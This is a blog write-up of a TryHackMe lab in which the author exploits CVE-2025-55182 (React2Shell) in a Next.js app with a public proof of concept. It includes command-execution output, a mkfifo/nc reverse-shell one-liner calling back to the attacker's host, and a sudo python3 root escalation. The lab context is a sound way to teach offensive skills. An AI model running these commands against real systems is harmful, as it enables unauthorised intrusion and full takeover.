---
layout: post
title: "Corp Website Writeup"
date: 2026-12-01
categories: [TryHackMe]
tags: [writeup, web]
---

Technical overview for the Corp Website TryHackMe room. Room here: [[room url]](https://tryhackme.com/room/lafb2026e7)

## Enumeration

Nmap:
```bash
rustscan -a -- -A <TARGET_IP>
...
Open 10.64.174.210:22
Open 10.64.174.210:3000
...
```

Findings:
 * Found no services running, lets try manually checking

Wappalizer:

<img width="536" height="671" alt="image" src="https://github.com/user-attachments/assets/0a3dd1c0-d8d2-40dd-922e-f3f5a46f1903" />

We found the site is using Next.js, on version 16.0.6. From there I looked up any vulerabilities and found: [this](https://securitylabs.datadoghq.com/articles/cve-2025-55182-react2shell-remote-code-execution-react-server-components/)

## Exploitation

We are going to exploit the React2Shell vulnerability, POC found [here](https://github.com/msanft/CVE-2025-55182/blob/main/poc.py)

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/thm/loveatfirstbreach]
└─$ vim poc.py
```

Now, lets try to exploit it

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/thm/loveatfirstbreach]
└─$ python3 poc.py http://10.64.174.210:3000 "id"
500
0:{"a":"$@1","f":"","b":"3WpzTMYEK9QGOeqIBQxrR"}
1:E{"digest":"uid=100(daniel) gid=101(secgroup) groups=101(secgroup),101(secgroup)"}
```

Nice!

## Finding Flags

Following the rce, lets try and find the user flag:
```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/thm/loveatfirstbreach]
└─$ python3 poc.py http://10.64.174.210:3000 "cat ~/user.txt"
500
0:{"a":"$@1","f":"","b":"3WpzTMYEK9QGOeqIBQxrR"}
1:E{"digest":"THM{*********}"}
```
Nice! To do anything else through, it seems like it would be easier with a shell of our own.

## Reverse Shell

Listener:
```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
```

Make a rev shell:
<img width="1250" height="809" alt="image" src="https://github.com/user-attachments/assets/0bb9788d-6a01-4737-928b-88ed812c66dc" />

Exploit:
```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/thm/loveatfirstbreach]
└─$ python3 poc.py http://10.64.174.210:3000 "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.x.x 4444 >/tmp/f"
```

Shell:
```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.x.x] from (UNKNOWN) [10.64.174.210] 38692
sh: can't access tty; job control turned off
/app $ pwd
/app
/app $ whoami
daniel
/app $
```

## Priv Esc

Low hanging fruit:
```bash
/app $ sudo -l
Matching Defaults entries for daniel on romance:
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for daniel:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User daniel may run the following commands on romance:
    (root) NOPASSWD: /usr/bin/python3
/app $
```

We can just get root from python:

```bash
User daniel may run the following commands on romance:
    (root) NOPASSWD: /usr/bin/python3
/app $ sudo python3 -c 'import os; os.system("/bin/ash")'
whoami
root
cat /root/root.txt
THM{*******}
```
*note: we are using /bin/ash instead of /bin/bash as this distro is alpine!*

## Notes

This was CVE-2025-55182 (React2Shell), "Remote code execution in React Server Components and Next.js" 

Thank you for reading!
